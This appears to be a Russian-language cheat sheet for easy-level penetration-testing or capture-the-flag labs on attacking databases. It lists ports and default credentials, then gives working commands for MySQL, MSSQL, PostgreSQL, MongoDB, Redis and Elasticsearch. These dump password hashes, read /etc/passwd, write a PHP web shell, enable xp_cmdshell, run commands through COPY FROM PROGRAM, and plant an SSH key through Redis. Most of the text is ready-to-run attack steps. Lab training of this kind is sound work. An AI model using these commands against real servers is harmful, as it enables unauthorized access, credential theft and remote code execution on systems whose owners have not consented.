# Easy 01: Поиск и эксплуатация уязвимостей баз данных

## Философия
На easy-уровне БД почти всегда компрометируется одним из трёх способов: **нет пароля вообще**, **дефолтный пароль**, или **порт открыт наружу, хотя не должен быть**. Задача — быстро проверить все стандартные СУБД по стандартному списку.

---

## 1. Разведка: какая СУБД перед нами

```bash
nmap -sV -p 1433,3306,5432,27017,6379,1521 IP
```

| Порт | СУБД |
|---|---|
| 1433 | MSSQL |
| 3306 | MySQL/MariaDB |
| 5432 | PostgreSQL |
| 27017 | MongoDB |
| 6379 | Redis |
| 1521 | Oracle |
| 5984 | CouchDB |
| 9200 | Elasticsearch |

---

## 2. MySQL / MariaDB

**Ищем:** пустой пароль root, дефолтные креды.
```bash
mysql -h IP -u root                # без пароля
mysql -h IP -u root -p             # пробуем common пароли
```
**Действия внутри:**
```sql
SHOW DATABASES;
USE mysql;
SELECT user, authentication_string FROM user;   -- хэши пользователей
SELECT LOAD_FILE('/etc/passwd');                 -- чтение файлов (если есть FILE-права)
SELECT 'shell code' INTO OUTFILE '/var/www/html/shell.php';  -- запись файла → RCE
```

---

## 3. MSSQL

```bash
# Через impacket, если известны креды или sa без пароля
impacket-mssqlclient sa@IP -windows-auth
```
**Внутри — включаем xp_cmdshell (частый путь к RCE):**
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

---

## 4. PostgreSQL

```bash
psql -h IP -U postgres    # дефолтные креды postgres:postgres
```
**Чтение файлов и RCE через COPY:**
```sql
CREATE TABLE t(data text);
COPY t FROM '/etc/passwd';
SELECT * FROM t;

-- RCE (если есть права superuser)
COPY t FROM PROGRAM 'id';
SELECT * FROM t;
```

---

## 5. MongoDB

**Часто вообще без аутентификации:**
```bash
mongo IP:27017
show dbs
use admin
db.system.users.find()
```

---

## 6. Redis

**Очень часто без пароля вовсе, разрешает произвольную запись файлов:**
```bash
redis-cli -h IP
KEYS *
CONFIG GET dir
```
**Классический путь до RCE через запись SSH-ключа:**
```
redis-cli -h IP
config set dir /root/.ssh/
config set dbfilename authorized_keys
set x "\n\nssh-rsa AAAA...твой_ключ...\n\n"
save
```

---

## 7. Elasticsearch (без авторизации по умолчанию в старых версиях)

```bash
curl http://IP:9200/_cat/indices?v
curl http://IP:9200/индекс/_search?pretty
```

---

## 8. Общий чек-лист

```
1. nmap на все стандартные порты БД
2. Пробуем root/admin без пароля
3. Пробуем дефолтные креды по названию СУБД
4. Если вошли — ищем таблицы users/credentials
5. Проверяем возможность чтения/записи файлов (путь к RCE)
6. searchsploit <название СУБД> <версия> на случай CVE
```
